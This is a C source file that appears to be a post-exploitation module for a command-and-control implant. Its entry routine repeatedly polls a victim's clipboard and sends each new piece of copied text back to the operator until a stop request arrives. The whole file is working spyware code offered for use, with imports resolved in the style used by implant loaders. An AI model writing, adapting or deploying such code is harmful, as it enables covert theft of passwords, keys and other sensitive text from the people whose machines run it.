#include "zofdefs.h"

WINBASEAPI BOOL WINAPI USER32$CloseClipboard( );
WINBASEAPI BOOL WINAPI USER32$ClosseClipboard( );
WINBASEAPI DWORD WINAPI USER32$GetClipboardSequenceNumber( );

WINBASEAPI INT WINAPI USER32$MessageBoxA( 
    HWND hWnd, 
    LPCSTR lpText, 
    LPCSTR lpCaption, 
    UINT uType 
);

DECLSPEC_IMPORT DWORD WINAPI KERNEL32$WaitForSingleObjectEx(
    HANDLE hHandle,
    DWORD  dwMilliseconds,
    BOOL   bAlertable
);

WINBASEAPI LPVOID WINAPI KERNEL32$GlobalLock( 
    HGLOBAL hMem 
);

WINBASEAPI BOOL WINAPI KERNEL32$GlobalUnlock( 
    HGLOBAL hMem 
);

WINBASEAPI HANDLE WINAPI USER32$GetClipboardData( 
    UINT uFormat 
);

WINBASEAPI BOOL WINAPI USER32$OpenClipboard( 
    HWND hWndNewOwner 
);

WINBASEAPI BOOL WINAPI KERNEL32$ExitThread( 
    DWORD dwExitCode 
);


VOID go( IN CHAR** Buffer,  IN ULONG Length, PVOID *DispatchCtx ) {
    
    g_AsyncCtx = DispatchCtx;
    DWORD Current = 0;
    HANDLE hStopEvent = NULL;

    ZaiuxDispatch( DispatchCtx, OUTPUT_SUCCESS, "[+] Capturing clipboard content\n" );

    hStopEvent = ZaiuxGetStopJobEvent( DispatchCtx );

    while ( TRUE ) {

        if ( USER32$OpenClipboard( NULL ) ) {

            DWORD NewSequence = USER32$GetClipboardSequenceNumber( );

            if ( NewSequence != Current ) {
                

                HANDLE ClipContent = USER32$GetClipboardData( CF_TEXT );

                if ( ClipContent ) {

                    char* ClipText = KERNEL32$GlobalLock( ClipContent );

                    if ( ClipText ) {

                        ZaiuxDispatch( DispatchCtx, OUTPUT_SUCCESS, "%s\n", ClipText );
                        KERNEL32$GlobalUnlock( ClipContent );

                    }

                }

                Current = NewSequence;

            }

            USER32$CloseClipboard( );

        }

        else {

            continue;

        }

        /* check if the event has been signaled (operator sent a stop request) */
        DWORD Wait = KERNEL32$WaitForSingleObjectEx( hStopEvent, 1000, FALSE );

        if ( Wait == WAIT_OBJECT_0 ) break;
        if ( Wait != WAIT_TIMEOUT ) break;

    }

    ZaiuxDispatch( DispatchCtx, OUTPUT_SUCCESS, "[+] Operator sent a stop request\n" );
    KERNEL32$ExitThread( 0 );

    return;
    
}

